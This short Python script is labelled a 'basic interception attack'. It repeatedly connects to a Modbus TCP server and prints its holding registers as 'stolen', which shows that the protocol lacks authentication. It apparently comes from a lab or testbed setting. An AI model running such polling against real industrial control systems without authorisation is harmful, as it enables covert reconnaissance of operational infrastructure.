"""
Basic interception attack.

This is essentially identical to the legitimate client polling the server, 
since the devices sit on the same network and are indistinguishable for the server.
"""
import time
from pymodbus.client import ModbusTcpClient

SERVER_HOST = "modbus-server"
SERVER_PORT = 502

START_ADDRESS = 0
REGISTER_COUNT = 10
POLL_INTERVAL = 5  # seconds


def main():
    client = ModbusTcpClient(SERVER_HOST, port=SERVER_PORT)
    print(f"attacker connecting to {SERVER_HOST}:{SERVER_PORT} ...")

    while True:
        if client.connect():
            rr = client.read_holding_registers(START_ADDRESS, REGISTER_COUNT)
            if not rr.isError():
                print(f"stolen holding registers: {rr.registers}")
            else:
                print(f"read error: {rr}")
        else:
            print("connection failed, retrying...")
        time.sleep(POLL_INTERVAL)


if __name__ == "__main__":
    main()
